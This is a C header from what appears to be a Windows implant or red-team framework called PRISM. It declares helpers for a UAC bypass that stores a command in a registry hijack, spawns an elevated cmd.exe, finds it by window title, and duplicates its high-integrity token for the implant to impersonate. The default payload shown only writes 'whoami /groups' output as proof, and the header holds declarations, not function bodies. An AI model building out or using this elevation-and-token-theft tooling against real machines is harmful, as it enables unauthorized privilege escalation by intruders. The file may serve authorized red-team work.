#ifndef PRISM_ELEV_HELPERS_H
#define PRISM_ELEV_HELPERS_H

#include <windows.h>
#include <sddl.h>

// Default silent payload: writes integrity proof, then idles long enough
// for the bypass module to locate it via Toolhelp32 and duplicate its
// token. The window title trick avoids needing the payload to know its
// own PID at compile time.
//
// Title format: "PRISM_ELEV_<pid>" — the bypass parses <pid> back out.
#define ELEV_PID_FILE   "C:\\Users\\user\\Desktop\\.prism_elev.pid"
#define ELEV_TITLE_PFX  "PRISM_ELEV_"
#define ELEV_PROOF_PATH "C:\\Users\\user\\Desktop\\elev_proof.txt"
#define ELEV_HELPER_EXE "C:\\Windows\\System32\\cmd.exe"

// Default silent payload string used when the operator doesn't pass a
// custom command to the bypass module.
//
// Example default:
//   PRISM_ELEV_<pid>
//   whoami /groups > C:\Users\user\Desktop\elev_proof.txt
//   ping -n 30 127.0.0.1 > nul
//
// The bypass parses the pid from the title, opens the process, grabs
// its token, duplicates as TokenPrimary, stores a reference for the
// implant to impersonate after the task returns.
#define ELEV_DEFAULT_PAYLOAD \
    "cmd.exe /c \"title PRISM_ELEV_%RANDOM% & whoami /groups > \"" ELEV_PROOF_PATH "\" & ping -n 30 127.0.0.1 > nul\""

// Blocking wait for a recently-spawned high-integrity child process.
// Iterates Process32First/Next looking for `child_name` with
// TokenIntegrityLevel >= High. When found, reads its PID back from the
// process window title (the payload sets `title PRISM_ELEV_<pid>`)
// and writes it to ELEV_PID_FILE for the implant core to read.
//
// Returns TRUE if a candidate PID was captured.
BOOL elev_wait_and_capture_token(const char* child_name, DWORD timeout_ms);

// Same as above but takes the elevation command verbatim instead of
// using ELEV_DEFAULT_PAYLOAD. The command string is what gets stored
// in the registry hijack.
BOOL elev_wait_and_capture_token_with_cmd(const char* child_name,
                                          const char* elev_cmd,
                                          DWORD timeout_ms);

#endif
